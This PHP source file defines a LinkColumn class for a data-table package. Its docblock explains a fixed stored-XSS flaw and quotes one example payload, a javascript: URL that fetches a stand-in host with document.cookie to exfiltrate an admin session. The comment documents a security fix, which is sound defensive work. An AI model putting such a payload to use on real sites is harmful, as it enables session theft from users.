<?php

declare(strict_types=1);

namespace Anil\DataTable\Columns;

use Closure;

/**
 * Renders the cell as an anchor.
 *
 * `->hrefAttribute('website')` is the documented way to link a column to a
 * stored URL, and the value went to `href` with only HTML escaping, which does
 * not restrict the *scheme*. A stored `javascript:fetch('//evil.tld/?c='+document.cookie)`
 * rendered as a live payload (`e()` turns `'` into `&#039;`, which the browser
 * decodes back to `'` inside the attribute), so one admin click exfiltrated the
 * session. Targets now come from {@see Concerns\HasLink}, which scheme-checks
 * every one of them.
 *
 * The `href*`/`newTab` vocabulary is kept as aliases of the `url*` names that
 * {@see TextColumn} already used, so the two columns finally speak one language.
 */
class LinkColumn extends Column
{
    use Concerns\HasLink;

    /** @var (Closure(mixed): string)|null */
    protected ?Closure $labelUsing = null;

    /**
     * Static link target for every row.
     *
     * @return $this
     */
    public function href(string $href): static
    {
        return $this->url($href);
    }

    /**
     * Resolve the link target from the row.
     *
     * @param Closure(mixed $row): ?string $callback
     *
     * @return $this
     */
    public function hrefUsing(Closure $callback): static
    {
        return $this->urlUsing($callback);
    }

    /**
     * Read the link target from a row attribute.
     *
     * @return $this
     */
    public function hrefAttribute(string $attribute): static
    {
        return $this->urlAttribute($attribute);
    }

    /** @return $this */
    public function newTab(bool $value = true): static
    {
        return $this->openInNewTab($value);
    }

    /**
     * Derive the anchor text from the row.
     *
     * @param Closure(mixed $row): string $callback
     *
     * @return $this
     */
    public function labelUsing(Closure $callback): static
    {
        $this->labelUsing = $callback;

        return $this;
    }

    /**
     * The link target for this row; '' when there is none or it is unsafe.
     *
     * Kept returning a string (rather than null) for backwards compatibility.
     * The blade treats '' as "render plain text".
     */
    public function resolveHref(mixed $row): string
    {
        return $this->resolveUrl($row) ?? '';
    }

    /** The anchor text for this row. */
    public function resolveLabel(mixed $row): string
    {
        if ($this->labelUsing !== null) {
            return $this->toValueString(($this->labelUsing)($row));
        }

        return $this->toValueString($this->getValue($row));
    }

    public function getView(): string
    {
        return 'datatable::columns.link';
    }
}
